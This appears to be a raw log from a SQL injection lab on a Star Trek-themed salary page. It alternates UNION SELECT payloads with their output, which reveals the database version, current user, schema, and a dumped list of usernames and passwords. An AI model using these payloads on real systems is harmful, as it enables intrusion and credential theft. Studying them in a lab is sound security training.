Username Salary james_kirk 25000 mr_spock 99000 leonard_mccoy 45000 nyota_uhura 39000 montgomery_scott 1250 hiraku_sulu 3500 pavel_chekov 2500

'union select @@version, null -- #

Username Salary 8.3.0

' union select username, password from users #

Username Salary james_kirk kobayashi_maru mr_spock 0nlyL0g!c leonard_mccoy hesDEADjim! nyota_uhura StarShine montgomery_scott ScottyDoesntKnow hiraku_sulu parking-break-on pavel_chekov 99victorvictor2

'union select current_user(), null #

Username john_harrison@%

' union select table_name, null from information_schema.tables where table_schema = database() -- #

Username users

' UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name = 'users' AND table_schema = database()-- #

Username first_name last_name password salary username